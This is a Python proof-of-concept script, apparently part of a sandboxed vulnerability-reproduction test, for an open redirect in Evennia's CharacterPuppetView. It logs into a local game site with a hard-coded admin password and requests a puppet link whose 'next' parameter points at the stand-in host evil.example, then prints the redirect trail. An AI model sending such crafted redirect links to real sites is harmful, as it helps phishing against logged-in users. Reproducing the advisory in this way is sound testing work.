"""SNYK-PYTHON-EVENNIA-6591326: Evennia's CharacterPuppetView redirects to request.GET["next"]
unvalidated. The victim (this process, a browser) is logged in to the game's website and opens
the crafted link /characters/puppet/<character>/?next=http://evil.example/."""
import re
import urllib.parse

from browser_client import Browser, parse_forms

BASE = "http://127.0.0.1:18641"
ALLOWED_HOSTS = ["127.0.0.1", "localhost"]          # game settings: ALLOWED_HOSTS


def login(br):
    resp, url, _ = br.request("GET", BASE + "/auth/login/")
    form = [f for f in parse_forms(resp.read().decode()) if "username" in f["fields"]][0]
    fields = dict(form["fields"], username="admin", password="Adm1n-pass-T3")
    br.opener.addheaders = [("Referer", url)]            # Django CSRF (same-origin)
    br.request("POST", urllib.parse.urljoin(url, form["action"]), data=fields)
    resp, url, _ = br.request("GET", BASE + "/characters/")
    return re.findall(r'href="(/characters/puppet/[^"?]+)', resp.read().decode())[0]


br = Browser(timeout=10)
with ANOTA_SYSCALL.URL.ALLOW(HOST=ALLOWED_HOSTS):
    puppet = login(br)                                # victim is logged in
    br.request("GET", BASE + puppet + "?next=" + urllib.parse.quote("http://evil.example/", safe=""))
for hop in br.trail:
    print(*hop)
